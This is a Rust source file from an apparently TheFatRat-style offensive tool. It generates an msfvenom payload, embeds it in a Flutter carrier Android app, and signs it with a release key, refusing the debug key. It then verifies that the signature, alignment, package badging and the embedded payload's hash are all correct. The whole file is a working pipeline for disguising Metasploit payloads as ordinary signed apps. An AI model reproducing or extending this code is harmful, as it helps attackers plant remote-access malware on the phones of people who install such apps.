use std::ffi::OsString;
use std::path::{Path, PathBuf};

use sha2::{Digest, Sha256};

use crate::config::RunContext;
use crate::error::{redact, FatratError};
use crate::exec;
use crate::flutter::{self, Abi};
use crate::msfvenom::{self, Artifact};
use crate::spec::{PayloadSpec, RouteId};
use crate::tools;

pub const DEFAULT_ORG: &str = "com.lab";
pub const DEFAULT_PROJECT: &str = "carrier";

#[derive(Clone, Copy, Debug, PartialEq, Eq, clap::ValueEnum)]
#[value(rename_all = "kebab-case")]
pub enum Via {
    Flutter,
    Apktool,
}

#[derive(Clone)]
pub struct KeystoreRef {
    pub path: PathBuf,
    pub alias: String,
    pub store_pass: String,
    pub key_pass: String,
}

impl std::fmt::Debug for KeystoreRef {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("KeystoreRef")
            .field("path", &self.path)
            .field("alias", &self.alias)
            .finish_non_exhaustive()
    }
}

impl KeystoreRef {
    pub fn validate(&self) -> Result<(), FatratError> {
        if !self.path.is_absolute() {
            return Err(spec_err(
                "/keystore/path",
                &self.path.display().to_string(),
                "must be an absolute path",
            ));
        }
        if self
            .path
            .as_os_str()
            .as_encoded_bytes()
            .iter()
            .any(|b| b.is_ascii_whitespace() || *b == 0)
        {
            return Err(spec_err(
                "/keystore/path",
                "[invalid path]",
                "whitespace and NUL are forbidden",
            ));
        }
        safe_identifier(&self.alias, "/keystore/alias")?;
        if self.store_pass.contains(['\n', '\r', '\0'])
            || self.key_pass.contains(['\n', '\r', '\0'])
        {
            return Err(spec_err(
                "/keystore/pass",
                "[redacted]",
                "control characters",
            ));
        }
        Ok(())
    }
}

#[derive(Clone, Debug)]
pub struct CarrierSpec {
    pub project_name: String,
    pub org: String,
    pub package: String,
    pub abi: Abi,
    pub keystore: KeystoreRef,
}

impl CarrierSpec {
    pub fn validate(&self) -> Result<(), FatratError> {
        safe_identifier(&self.project_name, "/project_name")?;
        safe_identifier(&self.org, "/org")?;
        safe_identifier(&self.package, "/package")?;
        self.keystore.validate()
    }

    pub fn kotlin_path(&self) -> String {
        format!("{}/{}", self.org.replace('.', "/"), self.project_name)
    }
}

/// Facade of the APK route: generates the payload, wraps it in the Flutter
/// carrier and publishes the signed APK.
pub async fn build_carrier(
    ctx: &RunContext,
    spec: &PayloadSpec,
    via: Via,
    keystore: KeystoreRef,
) -> Result<Artifact, FatratError> {
    match via {
        Via::Apktool => Err(FatratError::Tool(
            "the apktool injection is not wired yet (Fase 2b); use `--via flutter`".into(),
        )),
        Via::Flutter => build_flutter(ctx, spec, keystore).await,
    }
}

async fn build_flutter(
    ctx: &RunContext,
    spec: &PayloadSpec,
    keystore: KeystoreRef,
) -> Result<Artifact, FatratError> {
    if spec.route != RouteId::AndroidApkRaw {
        return Err(FatratError::Spec {
            field: "/route".into(),
            value: spec.route.name().into(),
            reason: "the APK carrier only accepts the android_apk_raw route".into(),
        });
    }
    keystore.validate()?;
    let payload = msfvenom::generate(ctx, spec, false).await?;
    let package = format!("{DEFAULT_ORG}.{DEFAULT_PROJECT}");
    let carrier = CarrierSpec {
        project_name: DEFAULT_PROJECT.into(),
        org: DEFAULT_ORG.into(),
        package,
        abi: Abi::Arm64V8a,
        keystore,
    };
    let project = flutter::generate_project(ctx, &carrier, &payload.path, ctx.tempdir.path())?;
    let apk = flutter::build_apk(ctx, &project).await?;
    drop(project);
    flutter::sign_and_verify(
        ctx,
        &apk,
        &carrier.keystore,
        &payload.path,
        &carrier.package,
    )
    .await
}

pub async fn sign_apk(
    ctx: &RunContext,
    apk: &Path,
    keystore: &KeystoreRef,
) -> Result<(PathBuf, Vec<String>), FatratError> {
    let tool = tools::find("apksigner")?;
    let bin = tool.resolve(ctx)?;
    let out = ctx.tempdir.path().join("signed.apk");
    let mut args = vec![OsString::from("sign")];
    args.extend(flags(&[
        ("--ks", &keystore.path.display().to_string()),
        ("--ks-key-alias", &keystore.alias),
        ("--ks-pass", "env:KS_PASS"),
        ("--key-pass", "env:KEY_PASS"),
        ("--v2-signing-enabled", "true"),
        ("--v3-signing-enabled", "true"),
        ("--min-sdk-version", &flutter::MIN_SDK.to_string()),
        ("--out", &out.display().to_string()),
    ]));
    args.push(apk.into());
    let secrets = [
        ("KS_PASS", keystore.store_pass.as_str()),
        ("KEY_PASS", keystore.key_pass.as_str()),
    ];
    flutter::run_wrapped(ctx, tool, &bin, &secrets, None, &args).await?;
    let argv = std::iter::once(bin.into_os_string())
        .chain(args.iter().cloned())
        .map(|arg| redact(&arg.to_string_lossy()))
        .collect();
    Ok((out, argv))
}

pub async fn check_signature(
    ctx: &RunContext,
    apk: &Path,
    keystore: &KeystoreRef,
) -> Result<(), FatratError> {
    let tool = tools::find("apksigner")?;
    let bin = tool.resolve(ctx)?;
    let mut args = flags(&[("verify", ""), ("--verbose", ""), ("--print-certs", "")]);
    args.push(apk.into());
    let out = flutter::run_wrapped(ctx, tool, &bin, &[], None, &args).await?;
    let text = text_of(&out);
    for scheme in ["v2", "v3"] {
        let needle = format!("Verified using {scheme} scheme");
        let signed = text
            .lines()
            .any(|l| l.contains(&needle) && l.trim_end().ends_with(": true"));
        if !signed {
            return Err(mismatch(
                apk,
                format!("apksigner verify: {scheme} scheme true"),
                "not reported".into(),
            ));
        }
    }
    let signer = fingerprint(&text, "Signer #1 certificate SHA-256 digest:")
        .ok_or_else(|| mismatch(apk, "signer SHA-256 digest".into(), "not reported".into()))?;
    let expected = keytool_digest(
        ctx,
        &keystore.path,
        &keystore.alias,
        Some(&keystore.store_pass),
    )
    .await?;
    if signer != expected {
        return Err(mismatch(apk, format!("signer digest {expected}"), signer));
    }
    let debug = debug_digest(ctx).await;
    if debug.as_deref() == Some(signer.as_str()) {
        return Err(mismatch(
            apk,
            "a release certificate that is not the Android debug key".into(),
            signer,
        ));
    }
    Ok(())
}

pub async fn check_alignment(ctx: &RunContext, apk: &Path) -> Result<(), FatratError> {
    let tool = tools::find("zipalign")?;
    let mut args = flags(&[("-c", ""), ("-P", "16"), ("-v", ""), ("4", "")]);
    args.push(apk.into());
    exec::run(ctx, tool, &args).await?.checked()?;
    Ok(())
}

pub async fn check_badging(ctx: &RunContext, apk: &Path, package: &str) -> Result<(), FatratError> {
    let tool = tools::find("aapt2")?;
    let mut args = flags(&[("dump", ""), ("badging", "")]);
    args.push(apk.into());
    let out = exec::run(ctx, tool, &args).await?.checked()?;
    let text = String::from_utf8_lossy(&out.stdout);
    let expected = [
        (
            format!("package: name='{package}'"),
            format!("package {package}"),
        ),
        (
            format!("sdkVersion:'{}'", flutter::MIN_SDK),
            format!("minSdkVersion {}", flutter::MIN_SDK),
        ),
        (
            format!("targetSdkVersion:'{}'", flutter::TARGET_SDK),
            format!("targetSdkVersion {}", flutter::TARGET_SDK),
        ),
    ];
    for (needle, expected) in expected {
        if !text.contains(&needle) {
            return Err(mismatch(apk, expected, "not reported".into()));
        }
    }
    Ok(())
}

pub fn check_payload(apk: &Path, payload: &Path) -> Result<(), FatratError> {
    let name = payload
        .file_name()
        .and_then(|n| n.to_str())
        .ok_or_else(|| FatratError::Tool("payload jar has no file name".into()))?;
    let wanted = format!("{}/{}", flutter::PAYLOAD_ASSET_DIR, name);
    let data = std::fs::read(apk)?;
    let (method, bytes) = zip_stored(&data, &wanted)
        .ok_or_else(|| mismatch(apk, format!("embedded asset {wanted}"), "absent".into()))?;
    if method != 0 {
        return Err(mismatch(
            apk,
            format!("{wanted} stored uncompressed"),
            format!("compression method {method}"),
        ));
    }
    let expected = sha256_hex(&std::fs::read(payload)?);
    let found = sha256_hex(bytes);
    if expected != found {
        return Err(mismatch(apk, format!("payload sha256 {expected}"), found));
    }
    Ok(())
}

pub async fn keytool_digest(
    ctx: &RunContext,
    keystore: &Path,
    alias: &str,
    pass: Option<&str>,
) -> Result<String, FatratError> {
    let tool = tools::find("keytool")?;
    let bin = tool.resolve(ctx)?;
    let mut args = flags(&[
        ("-list", ""),
        ("-v", ""),
        ("-keystore", &keystore.display().to_string()),
        ("-alias", alias),
    ]);
    let secrets: Vec<(&str, &str)> = match pass {
        Some(secret) => {
            args.extend(flags(&[("-storepass:env", "KS_PASS")]));
            vec![("KS_PASS", secret)]
        }
        None => {
            args.extend(flags(&[("-storepass", flutter::DEBUG_KEY_STORE_PASS)]));
            Vec::new()
        }
    };

    let out = flutter::run_wrapped(ctx, tool, &bin, &secrets, None, &args).await?;
    let text = text_of(&out);
    fingerprint(&text, "SHA256:").ok_or_else(|| {
        FatratError::Tool(format!(
            "keytool: no SHA256 fingerprint for {}",
            keystore.display()
        ))
    })
}

/// The debug key is generated per machine, so its digest is read from the local
/// debug keystore instead of being hardcoded.
async fn debug_digest(ctx: &RunContext) -> Option<String> {
    let mut candidates = vec![ctx.thetustrat_home.join("android/debug.keystore")];
    if let Some(home) = std::env::var_os("HOME") {
        candidates.push(PathBuf::from(home).join(".android/debug.keystore"));
    }
    for candidate in candidates {
        if !candidate.is_file() {
            continue;
        }
        let digest = keytool_digest(ctx, &candidate, flutter::DEBUG_KEY_ALIAS, None).await;
        if let Ok(digest) = digest {
            return Some(digest);
        }
    }
    None
}

fn mismatch(apk: &Path, expected: String, found: String) -> FatratError {
    FatratError::VerificationFailed {
        artifact: apk.display().to_string(),
        expected,
        found,
    }
}

pub fn fingerprint(text: &str, prefix: &str) -> Option<String> {
    text.lines().find_map(|line| {
        line.trim()
            .strip_prefix(prefix)
            .map(|value| value.trim().replace(':', "").to_ascii_lowercase())
    })
}

pub fn sha256_hex(data: &[u8]) -> String {
    Sha256::digest(data)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

fn flags(items: &[(&str, &str)]) -> Vec<OsString> {
    items
        .iter()
        .flat_map(|(flag, value)| {
            Some(OsString::from(*flag))
                .into_iter()
                .chain((!value.is_empty()).then(|| OsString::from(*value)))
        })
        .collect()
}

fn text_of(out: &crate::exec::ExecOutput) -> String {
    format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    )
}

/// Finds a stored ZIP entry by scanning the local file headers: no `zip` crate is
/// available and the payload asset is stored uncompressed, so the entry bytes can
/// be hashed without inflating them.
fn zip_stored<'a>(data: &'a [u8], name: &str) -> Option<(u16, &'a [u8])> {
    let mut at = 0usize;
    while let Some(offset) = data
        .get(at..)?
        .windows(4)
        .position(|window| window == b"PK\x03\x04")
        .map(|found| found + at)
    {
        at = offset + 4;
        let name_len =
            u16::from_le_bytes(data.get(offset + 26..offset + 28)?.try_into().ok()?) as usize;
        let extra_len =
            u16::from_le_bytes(data.get(offset + 28..offset + 30)?.try_into().ok()?) as usize;
        let entry = data.get(offset + 30..offset + 30 + name_len)?;
        if entry != name.as_bytes() {
            continue;
        }
        let method = u16::from_le_bytes(data.get(offset + 8..offset + 10)?.try_into().ok()?);
        let size =
            u32::from_le_bytes(data.get(offset + 18..offset + 22)?.try_into().ok()?) as usize;
        let start = offset + 30 + name_len + extra_len;
        return Some((method, data.get(start..start + size)?));
    }
    None
}

fn safe_identifier(value: &str, field: &str) -> Result<(), FatratError> {
    let bad = |reason: &str| spec_err(field, value, reason);
    if value.is_empty() || value.len() > 255 {
        return Err(bad("length must be 1..=255"));
    }
    if value.starts_with('-') || value.contains("..") {
        return Err(bad("leading dash or `..` (argument injection)"));
    }
    if !value
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || b"._-".contains(&b))
    {
        return Err(bad("only [A-Za-z0-9._-] allowed"));
    }
    Ok(())
}

fn spec_err(field: &str, value: &str, reason: &str) -> FatratError {
    FatratError::Spec {
        field: field.into(),
        value: value.into(),
        reason: reason.into(),
    }
}
